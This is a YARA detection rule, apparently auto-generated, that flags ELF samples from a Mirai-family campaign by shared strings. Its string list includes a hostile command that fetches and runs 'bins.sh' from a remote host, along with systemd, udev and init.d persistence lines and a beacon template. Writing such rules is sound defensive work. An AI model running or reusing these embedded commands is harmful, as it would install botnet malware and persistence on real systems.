rule Sightlines_tlsh_9431e761_mirai
{
    meta:
        author = "Sightlines (automatically generated)"
        description = "Strings shared by the samples of campaign tlsh-9431e761"
        date = "2026-12-25"
        campaign = "tlsh-9431e761"
        family = "mirai"
        hash = "1090190b24fcd7c9e1465f4eaedc255a178ebe382c09a4a94aaecd48171cf7c3"
        reference = "https://sourcediver42.github.io/sightlines/campaigns/tlsh-9431e761.json"
        license = "Detection Rule License (DRL) 1.1"
    strings:
        $s0 = "cat > \"$d/network-dispatch.service\" <<EOF" ascii
        $s1 = "{\"id\":\"%s\",\"cmp\":\"%s\",\"stage\":\"beacon\",\"uptime\":%u,\"token\":\"eyJhbGciOiJIUzI1NiJ9.decoy.token\"}" ascii
        $s2 = "ln -sf \"$d/network-dispatch.service\" \"$d/multi-user.target.wants/network-dispatch.service\"" ascii
        $s3 = "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8" ascii
        $s4 = "/root/.config/systemd/user/network-dispatch.service" ascii
        $s5 = "/etc/udev/rules.d/99-network-dispatch.rules" ascii
        $s6 = "!* SH cd /tmp; wget http://%s/bins.sh; sh bins.sh" ascii
        $s7 = "Cache-Control: no-cache, no-store, must-revalidate" ascii
        $s8 = "option post_install_hook /etc/init.d/network-dispatch" ascii
        $s9 = "Noise_IKpsk2_25519_ChaChaPoly_BLAKE2s" ascii
        $s10 = "rc_startup=/etc/init.d/network-dispatch start" ascii
        $s11 = "SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.6" ascii
    condition:
        uint32(0) == 0x464C457F and filesize < 1048576 and 4 of them
}
